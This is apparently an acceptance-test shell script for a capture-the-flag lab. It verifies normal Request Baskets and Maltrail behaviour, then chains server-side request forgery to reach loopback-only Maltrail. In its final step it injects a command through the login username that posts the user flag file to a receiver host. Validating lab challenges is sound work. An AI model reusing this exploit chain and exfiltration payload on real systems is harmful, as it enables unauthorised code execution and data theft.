#!/bin/sh
set -eu

TARGET="${SAU_TARGET:-http://sau-target:55555}"
RECEIVER="${SAU_RECEIVER:-http://sau-receiver:8080}"
EXPECTED_USER_FLAG="${EXPECTED_USER_FLAG:?EXPECTED_USER_FLAG must be supplied from the immutable release manifest}"

echo "[1/6] Wait for the isolated receiver"
ready=false
for _ in $(seq 1 30); do
  if curl -fsS --max-time 2 "$RECEIVER/healthz" >/dev/null 2>&1; then
    ready=true
    break
  fi
  sleep 1
done
test "$ready" = true

echo "[2/6] Check Request Baskets normal UI and direct service boundary"
curl -fsS --max-time 4 "$TARGET/web" | grep -Fq "Request Baskets"
if curl -fsS --max-time 2 http://sau-target:80/ >/dev/null 2>&1; then
  echo "Maltrail must not be reachable directly from the learner-facing interface" >&2
  exit 1
fi

echo "[3/6] Exercise native basket create, configure, forwarding, request history and delete"
created="$(curl -fsS --max-time 5 -X POST "$TARGET/api/baskets/sau-business" \
  -H 'Content-Type: application/json' \
  --data-binary '{"forward_url":"http://sau-receiver:8080/normal","proxy_response":true,"capacity":200}')"
token="$(printf '%s' "$created" | python3 -c 'import json,sys; print(json.load(sys.stdin)["token"])')"
config="$(curl -fsS --max-time 5 -H "Authorization: $token" "$TARGET/api/baskets/sau-business")"
printf '%s' "$config" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["forward_url"]=="http://sau-receiver:8080/normal" and d["proxy_response"] is True'
response="$(curl -fsS --max-time 5 -X POST "$TARGET/sau-business" --data 'ticket=normal-workflow')"
test "$response" = "business-ok"
requests="$(curl -fsS --max-time 5 -H "Authorization: $token" "$TARGET/api/baskets/sau-business/requests")"
printf '%s' "$requests" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["total_count"] >= 1 and d["requests"][0]["method"] == "POST"'
curl -fsS --max-time 5 -X DELETE -H "Authorization: $token" "$TARGET/api/baskets/sau-business" -o /dev/null

echo "[4/6] Reach the genuine loopback-only Maltrail application through Request Baskets"
curl -fsS --max-time 5 -X POST "$TARGET/api/baskets/sau-probe" \
  -H 'Content-Type: application/json' \
  --data-binary '{"forward_url":"http://127.0.0.1:80","proxy_response":true,"expand_path":true,"capacity":200}' \
  -o /dev/null
html="$(curl -fsS --max-time 5 "$TARGET/sau-probe/")"
printf '%s' "$html" | grep -Fq "<title>Maltrail</title>"
printf '%s' "$html" | grep -Fq "Powered by"
curl -fsS --max-time 5 -o /tmp/sau-main.js "$TARGET/sau-probe/js/main.js"
grep -Fq "Log In" /tmp/sau-main.js

echo "[5/6] Verify the native Maltrail login workflow"
nonce="normal-$(date +%s)-$$"
password_hash="$(printf 'changeme!' | sha256sum | awk '{print $1}')"
login_hash="$(printf '%s' "${password_hash}${nonce}" | sha256sum | awk '{print $1}')"
login_status="$(curl -sS --max-time 5 -o /tmp/sau-login-response -w '%{http_code}' \
  -c /tmp/sau-cookies -X POST \
  --data-urlencode 'username=admin' \
  --data-urlencode "hash=${login_hash}" \
  --data-urlencode "nonce=${nonce}" \
  "$TARGET/sau-probe/login")"
test "$login_status" = "200"
grep -Fq "Login success" /tmp/sau-login-response
whoami="$(curl -fsS --max-time 5 -b /tmp/sau-cookies "$TARGET/sau-probe/whoami")"
test "$whoami" = "admin"
trails="$(curl -fsS --max-time 5 "$TARGET/sau-probe/trails")"
test -n "$trails"
counts="$(curl -fsS --max-time 5 -b /tmp/sau-cookies "$TARGET/sau-probe/counts?from=$(date +%F)&to=$(date +%F)")"
printf '%s' "$counts" | python3 -c 'import json,sys; assert isinstance(json.load(sys.stdin), dict)'
events_status="$(curl -sS --max-time 5 -b /tmp/sau-cookies -o /tmp/sau-events -w '%{http_code}' "$TARGET/sau-probe/events?date=$(date +%F)")"
test "$events_status" = "200"

echo "[6/6] Verify real Maltrail login command injection executes as puma and reads the baked User Flag"
payload='ci"; curl -fsS -X POST -H "X-Run-As: $(id -un)" --data-binary "$(cat /home/puma/user.txt)" http://sau-receiver:8080/user-flag >/dev/null; #'
nonce="invalid-$(date +%s)-$$"
injection_status="$(curl -sS --max-time 8 -o /tmp/sau-injection-response -w '%{http_code}' \
  -X POST \
  --data-urlencode "username=${payload}" \
  --data-urlencode 'hash=invalid' \
  --data-urlencode "nonce=${nonce}" \
  "$TARGET/sau-probe/login")"
test "$injection_status" = "401"

expected_hash="$(printf '%s' "$EXPECTED_USER_FLAG" | sha256sum | awk '{print $1}')"
received=false
for _ in $(seq 1 20); do
  result="$(curl -fsS --max-time 2 "$RECEIVER/result" 2>/dev/null || true)"
  if printf '%s' "$result" | python3 -c 'import json,sys; d=json.load(sys.stdin); sys.exit(0 if d.get("received") else 1)' 2>/dev/null; then
    printf '%s' "$result" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert d["user"] == "puma"'
    actual_hash="$(printf '%s' "$result" | python3 -c 'import json,sys; print(json.load(sys.stdin)["flag_sha256"])')"
    test "$actual_hash" = "$expected_hash"
    received=true
    break
  fi
  sleep 1
done
test "$received" = true

echo "SAU_USER_STAGE_ACCEPTED"
